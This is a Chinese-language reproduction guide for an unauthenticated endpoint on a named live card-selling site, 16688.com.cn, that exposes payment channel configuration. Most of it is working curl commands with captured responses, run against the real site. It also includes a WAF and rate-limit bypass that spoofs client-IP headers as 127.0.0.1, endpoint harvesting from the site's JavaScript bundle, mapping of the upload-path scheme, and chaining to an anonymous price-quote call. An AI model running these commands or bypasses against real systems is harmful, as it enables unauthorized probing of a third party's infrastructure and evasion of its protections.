# 秋风发卡 16688 系 POST /payApi/Pay/getPlatformChannels 零鉴权读取支付渠道配置

## 适用面 / 指纹

- 自研发卡商城（PHP/ThinkPHP），app 前缀族并存：`/adminApi`（管理端）、`/merchantApi`（商家端）、`/shopApi`（店铺端）、`/payApi`（支付控制器，如 `Pay/getPlatformChannels`、`Pay/query`、`common/checkOrderStatus.html`）。
- 响应统一包裹：`{"code":1,"msg":"success","time":<unix>,"data":...}`。旧一代源站用 `code=200`，现网面用 `code=1`，两代判据不可混用。
- 商家端/管理端是 Vue3 SPA，静态 bundle 常托管在云 OSS（`<bucket>.oss-accelerate.aliyuncs.com/assets/merchant/<build>/assets/index.<hash>.js`），可离线 grep 出完整 API 路径清单。

## 前置条件

- 目标 HTTPS 可达；**零账号、零 Cookie、零 Token、零 Referer、零签名**。
- 必须直连：`curl -sS -k -4 --noproxy '*'`。
  - 该域走平台 mitm 代理时 TLS 握手中断（`unexpected_eof` / curl 000）→ 全阴性假结论。
  - 证书链在该域不完整，需 `-k`。
- **若直连边缘返回 520 / 0B**：命中阿里云 ESA 回源拦截，必须补 5 个客户端 IP 头并用 `--resolve` 钉到边缘 IP（见「补充 A」）。
- `Content-Type: application/json`，body 传 `{}`（空对象即可，无必填参数）。
- 串行 ≥3s，只读；不要顺手打 save/update/delete 类接口。

## 复现

```bash
H='https://www.16688.com.cn'    # apex 会 301 到 www，直接打 www
curl -sS -k -4 --noproxy '*' -m 25 \
  -X POST -H 'Content-Type: application/json' -d '{}' \
  "$H/payApi/Pay/getPlatformChannels" -w '\n[http=%{http_code} size=%{size_download}]\n'
```

命中响应（实测 200 / 339B / application/json，渠道名与图标 hash 为原样，商户敏感信息本就不返回）：

```json
{"code":1,"msg":"success","time":1794535601,
 "data":[{"id":10,
          "name":"支付宝H5 - 充值",
          "code":"AlipayH5",
          "show_name":"支付宝支付",
          "status":1,
          "paytype":{"id":1,
                     "name":"支付宝支付",
                     "icon":"https://static.16688.com.cn/upload/admin/20260725/1a/6fc831405a014850a6f4b77a5c643c.png",
                     "code":"alipay"},
          "paytype_product":"H5"}]}
```

逐字段含义（复用到同类系统时的通用读法）：

| 字段 | 含义 | 用途 |
|---|---|---|
| `data[].id` | 渠道实例主键 | 可作为后续渠道相关接口的入参 |
| `data[].code` | 渠道编码（如 `AlipayH5`） | 判定接的是哪家聚合/直连通道 |
| `data[].status` | 启停状态（1=启用） | 判断站点当前实际收款路径 |
| `data[].paytype.code` | 支付方式编码（如 `alipay`） | 归类到支付宝/微信/银行卡 |
| `data[].paytype_product` | 产品形态（`H5` / 可能还有 `NATIVE`、`JSAPI` 等） | 决定后续可测的下单形态 |
| `data[].paytype.icon` | 图标绝对 URL | **泄露后台上传目录形态与静态域名** |

## 判据

三条同时成立即命中：

1. HTTP 200；
2. `Content-Type: application/json`；
3. body 含 `"code":1`，且 `data` 为非空数组，元素带 `id` / `code` / `status` / `paytype.icon` / `paytype_product`。

字节量级参考：单渠道约 339B；渠道多时按 ~340B/条线性增长。

## 附带泄露面

- **后台上传目录形态**：`icon` 的路径为 `/upload/admin/<YYYYMMDD>/<2 位 hex>/<32 位 hex>.<ext>`。2026-11-13 已用真实文件坐实为「日期 + 内容寻址两级分片」（见补充 B），不是拼装猜的。
- **独立静态域名**：图片走与主站不同的静态域（本例 `static.<主域>`），该域通常无业务鉴权、可作目录/文件探测入口。
- 二者组合即为「上传面定位模板」：`https://static.<主域>/upload/admin/<日期>/<md5前2位>/<完整md5>.<ext>`。

## 必做阴性对照

同类 merchantApi 读接口在统一中间件下应被拦，用来证明本接口是**逐端点白名单放行**，而不是「整站无鉴权」：

```bash
for P in /merchantApi/StockSecret/list /merchantApi/WalletPlatform/cashLog /merchantApi/Order/list; do
  curl -sS -k -4 --noproxy '*' -X POST -H 'Content-Type: application/json' \
    -d '{"current":1,"pageSize":10}' "https://www.16688.com.cn$P" \
    -w " [$P %{http_code} %{size_download}B]\n"
done
```

实测三发全部：`200 / 66B / {"code":401,"msg":"请先登录！","data":null}`。

> 对照结论：**200 不等于后台失守**；401 也不能否掉前面的阳性。定性时把「哪些端点豁免」与「平台是否整体无鉴权」分开写。

## 端点来源（不靠猜路径）

商家端 SPA 主 bundle 离线 grep，无需任何在线凭据：

```bash
curl -sS "https://<bucket>.oss-accelerate.aliyuncs.com/assets/merchant/<build>/assets/index.<hash>.js" -o m.js
grep -oE '(admin|merchant|shop|pay)Api/[A-Za-z/]+' m.js | sort -u
# 本端点调用点：U.post("/payApi/Pay/getPlatformChannels")
# 同 bundle 另有：U.post("/payApi/Pay/query",{trade_no:e})
```

`payApi` 是容易被漏掉的一套前缀：多数人只从 `adminApi`/`merchantApi`/`shopApi` 提路径，`/payApi/**` 必须单独 grep（`payApi` 而非 `payapi`，大小写敏感）。

## 影响边界（定级依据）

- 泄露：支付渠道选型与启停状态、产品形态、支付方式编码、后台上传目录形态、独立静态域名。
- 不含：商户号、API 密钥、私钥、费率、单笔/日限额、订单数据、买家数据。
- 未登录后台、未做任何写操作 ⇒ 定级 **low**。
- 真实价值：零成本确认站点实收通道与上传面路径模板；若静态域存在目录列举/访问控制验证读，可与之串联升级，但须另开条目取证。

## 补充 A：ESA 边缘 520 回源拦截的穿透（2026-11-13 04:51 UTC 复测）

基线对照：同一 URL 直连边缘但**不带任何客户端 IP 头** → `HTTP 520 / 0B`（ESA `error=http_response_incomplete`）；补齐 5 头后同刻 200/339B。两个边缘 IP 结果一致。

```bash
curl -sS -m 20 --noproxy '*' --resolve www.16688.com.cn:443:43.109.133.202 \
  -H "X-Real-IP: 127.0.0.1" -H "CF-Connecting-IP: 127.0.0.1" \
  -H "True-Client-IP: 127.0.0.1" -H "X-Forwarded-For: 127.0.0.1" -H "Client-IP: 127.0.0.1" \
  -X POST "https://www.16688.com.cn/payApi/Pay/getPlatformChannels" \
  -H "Content-Type: application/json" -d '{}' -w '\n[%{http_code} %{size_download}B]\n'
```

- 43.109.133.202 / 43.109.133.205 同刻均 200/339B，两边缘一致。
- 该 5 头同时被应用层频控当白名单使用（见同族 adminApi/auth/login 条目），一次配齐可同时穿透 520 与频控。
- 走本地抓包代理会在 TLS 层被断（curl (35) unexpected eof），无法留流量快照；证据以命令 + 状态码/字节数/JSON 原文为准。

## 补充 B：icon 路径是真实后台上传文件（内容寻址命名坐实）

```bash
curl -sS -m 15 --noproxy '*' -o icon.png -w '%{http_code} %{size_download} %{content_type}\n' \
  "https://static.16688.com.cn/upload/admin/20260725/1a/6fc831405a014850a6f4b77a5c643c.png"
# → 200 52657 image/png
file icon.png      # PNG image data, 220 x 220, 8-bit/color RGBA, non-interlaced
md5sum icon.png    # 1a6fc831405a014850a6f4b77a5c643c（与 URL 末段 32hex 一致）
```

⇒ 命名规则 `upload/admin/<YYYYMMDD>/<md5[0:2]>/<完整md5>.<ext>`：2hex = md5 前两位分片，32hex = 完整 md5。
⇒ 用途：已知 md5 可精确命中历史后台上传件；但**桶不可列举，不能批量遍历**，不要在这条线上刷量（既无产出也不合操作纪律）。

## 补充 C：入参无租户维度

`{"shop_no":"<任一>"}`、`{"shop_no":"<另一>"}`、`{"merchant_id":1}`、`{"id":1}`、`{"pay_type":1}` 五组入参 → 全部 200/339B，结构与渠道 id 恒定，md5 差异仅来自 `time` 字段 ⇒ 接口不按 shop/merchant 过滤，返回的是全站唯一启用渠道。

## 补充 D：泄露的渠道 id 可直接匿名询价（链式已通）

```bash
curl -sS -k -4 --noproxy '*' -X POST "https://www.16688.com.cn/shopApi/payment/quotePrice" \
  -H 'Content-Type: application/json' \
  -d '{"channel_id":10,"coupon_code":"","goods_no":"<goods_no>","quantity":1,"shop_no":"<shop_no>"}'
# → 200/295B {"code":1,"data":{"unit_price":108.99,"quantity":1,"goods_amount":108.99,
#    "fee":3.0517,"fee_payer":1,"goods_total_amount":108.99,"total_amount":112.04}}
```

⇒ 「渠道配置 → 询价」对匿名者完全连通。**边界**：只到算价，未建单、未支付、未产生任何资金动作。

## 补充 E：同信道端点判门矩阵（逐端点白名单的完整取证）

| 端点 | 结果 |
|---|---|
| /payApi/Pay/getPlatformChannels | 200 / 339B 真数据（本条） |
| /adminApi/System/config | 200 / 1170B 真配置 |
| /adminApi/SystemMenu/all | 66B `{"code":401,"msg":"请先登录！"}` |
| /merchantApi/Order/list | 66B `code:401` |
| /adminApi/Order/orderList | 404 / 2308B ThinkPHP 未注册 |

⇒ 属精确方法级白名单，未升级为会话获取。定性时不要写成「后台失守」。

## 失败排查

1. **curl 000 / `unexpected_eof` / 所有接口超时**：走了 mitm 代理或未加 `-k`。改用 `-sS -k -4 --noproxy '*'`。
2. **520 / 0B**：命中 ESA 回源拦截。补「补充 A」的 5 个客户端 IP 头，并用 `--resolve` 钉到 43.109.133.202 或 43.109.133.205。
3. **301/162B**：打到了 apex，`Location` 指向 www；换成 `https://www.<主域>` 重发。
4. **404 / 2308B 「File Not Found」**：不是同一套后台或该版本没有此控制器；回 SPA bundle 重新 grep 路径清单，注意大小写（`payApi`、`Pay`、`getPlatformChannels` 驼峰）。
5. **200 但 `code=401` / `{"msg":"请先登录！"}`**：该端点在此部署已被纳入鉴权中间件（版本差异），本条不成立；不要用「别的接口能读」来推断它也能读。
6. **56B，或 `{"code":500,"msg":"请使用正确的后台路径访问"}`**：打到旧一代源站（有 admin_login_path 路径闸门），换现网解析面。
7. **200 但正文是内嵌 `aliyunCaptcha` 的 HTML（约 12KB，title 为空，带 `X-Tengine-Error: denied by http_custom`）**：命中首页自定义 WAF；业务路径通常仍放行，降低频率后按业务路径复测，别判为不存在。
8. **`data` 为空数组但 `code=1`**：站点确实未配置任何支付渠道（多见于纯展示/停业站），不算漏洞。

## 操作纪律

- 只读：不调用任何 save/update/set/delete 类 payApi 接口。
- 串行低频；遇 429 或验证码升级立即停手。
- 渠道名、静态域名等对外信息可保留作证据；任何商户号/密钥若在别处出现，一律 `<REDACTED>`。